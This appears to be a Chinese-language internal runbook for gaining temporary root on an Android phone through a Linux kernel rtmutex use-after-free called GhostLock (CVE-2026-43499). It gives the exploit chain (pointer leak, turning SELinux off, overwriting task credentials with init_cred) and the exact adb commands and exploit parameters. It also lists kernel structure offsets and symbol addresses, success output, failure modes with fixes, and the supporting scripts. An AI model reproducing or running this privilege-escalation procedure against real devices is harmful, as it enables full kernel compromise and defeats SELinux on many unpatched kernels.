# 03 · GhostLock 临时 root（CVE-2026-43499）

## 1. 漏洞

- **CVE-2026-43499（GhostLock）**：`rtmutex` 的 use-after-free。
  `futex_requeue()` 在 PI 链回滚时调用 `remove_waiter()`，该函数用 `current` 而不是
  `waiter->task` 去清 `pi_blocked_on`，导致 waiter 的 `pi_blocked_on` 残留悬垂指针。
- 影响范围：Linux **2.6.39 – 6.1.174**（已修 6.18.27+/6.12.86+/6.6.140+/6.1.175+）。
- 本机内核 5.4.281 **在范围内且未打补丁** ⇒ 可用。

## 2. 我们用的链（三道相）

| 相 | 动作 | 目的 |
|---|---|---|
| 相 0 | punch（UAF 触发） | 泄漏内核指针 `S`（slide 基线） |
| 相 1 | 写 `selinux_state` 的 enforce | `1 → 0`，让 SELinux 变 permissive |
| 相 3 | hijack：写 `task->cred` = `init_cred` | 让指定子进程拿到 uid 0 |

相 2 / 相 4 在本机被跳过（`ph2=0`；`DIAG=0` 时相 3/4 不走"打干净零页"分支）。

## 3. 三个组件

```
perfips.c      → 采 15s perf IP 样本，得到内核地址分布
slide_neo5s.py → 从 IP 样本解出本次开机的 KASLR slide（判据：正对照 ≥3 命中、第二名 < 第一名一半）
pr (pr.c)      → 真正打靶（refs/iqoo-z6-temp-root/cm57/pr.c，未改源码，靠参数驱动）
```

编译：`bash ghostlock/build_all.sh`（NDK clang，`prbin` 动态 PIE、`perfips` 静态）。

## 4. 打靶命令

```bash
bash ghostlock/run_stage1.sh          # 完整流程：reboot → 采 IP → 解 slide → 打靶
# 或手动：
adb shell "/data/local/tmp/perfips 15 173 > /data/local/tmp/ips.txt"
python ghostlock/slide_neo5s.py ghostlock/ips.txt     # 输出 SLIDE <hex>
adb shell "/data/local/tmp/pr \$S hammer hijack shape2 sen victim shell \
  ph2=0 ncopy5 shots=25 maxr=8 nph=7 rounds=200 wcpu=6 mcpu=0 kids \
  post=/data/local/tmp/xxx.sh"
```

## 5. 成功判据（全部满足）

```
[KID>out] uid=0(root) gid=0(root) context=u:r:kernel:s0
          CapEff: 0000003fffffffff   Seccomp: 0
[SEN] enforce [1] → [0]
[SEN] ★★★ 2 道「只有 SELinux 会拦」的关卡放开 ⇒ MAC 真的失效了 ★★★
[DONE] 全流程结束(没炸)
```

## 6. 关键结构偏移（反汇编 neo5s.elf 实测，非猜测）

| 字段 | 偏移 | 来源 |
|---|---|---|
| `task_struct.comm` | 0x200–0x400（扫描窗口） | pr.c 记录结构假设 |
| `task_struct.prio` | 0xb4 | `remove_waiter` 反汇编 |
| `task_struct.pi_waiters` | 0x928 | 同上 |
| `task_struct.pi_waiters_leftmost` | 0x930 | 同上 |
| `task_struct.pi_blocked_on` | 0x940 | 同上（漏洞本体） |
| `task_struct.real_cred` | 0x840 | `prepare_kernel_cred` 反汇编 |
| `task_struct.cred` | 0x848 | `__arm64_sys_getuid` 反汇编 |
| `task_struct.real_parent` | 0x6a0 | `__arm64_sys_getppid` 反汇编 |

**重要**：这些偏移与 iQOO Z6（SM7325，同 5.4.281-qgki）**完全一致** —— vivo 对两个平台用同一份 GKI 布局。
我们验证过符号地址也逐个相同（`init_task 0xffffffc01292e200`、`commit_creds 0xffffffc01031f0a0` 等）。

## 7. 失败模式（血泪）

| 现象 | 根因 | 对策 |
|---|---|---|
| 同 boot 第二次打靶必卡死 | 相 0 punch 只对首次有效 | reboot 重来，一次开机一枪 |
| 扫描后 `main task hits 0`，一发不盲打 | `find_self_task` 假阳性/漏检 | 加几何闸门（见下） |
| 相 3 后 panic 重启 | MTASK 是假阳性，`MTASK+0x848` 写到非 task_struct | 校验 TASK 与 MTASK 的物理邻近性 |
| 扫描耗时 5 分钟 | 全窗扫 1GB | 限扫描带 `SLA_SCAN_LO/HI = 0x14000000/0x16000000`（320–352MB） |

**几何闸门**：真靶子场景下 TASK 与 MTASK 应落在同一 slab（成功案例只差 `0x4600`），
假阳性案例差 `162MB`。阈值定为 64MB，超了就不盲打。

## 8. 脚本清单（ghostlock/）

| 脚本 | 用途 |
|---|---|
| `run_stage1.sh` | 完整打靶（reboot + 采 IP + 打靶 + post） |
| `run_ksu_v16.sh` … `v20.sh` | 各轮 KSU 测试专用（post 不同） |
| `post_*.sh` | 打靶成功后以 root 执行的收尾脚本 |
| `absmod.c` | 把 ko 的未定义符号改 SHN_ABS 后 `init_module` |
| `patch_probe*.py` | 给 KSU 源码插落盘探针 |
| `elf_patch_dev.py` | 把 ko 的 this_module 重排成设备布局（见 docs/04） |
| `slide_neo5s.py` | 从 perf IP 解 slide |

## 9. 可用性现状

- 成功率：多次成功（`pr_neo5s_success.log`），偶发扫描失败与打完卡死。
- 每次开机需人工执行一遍，**无法常驻** —— 这就是要做 KSU 常驻的原因。
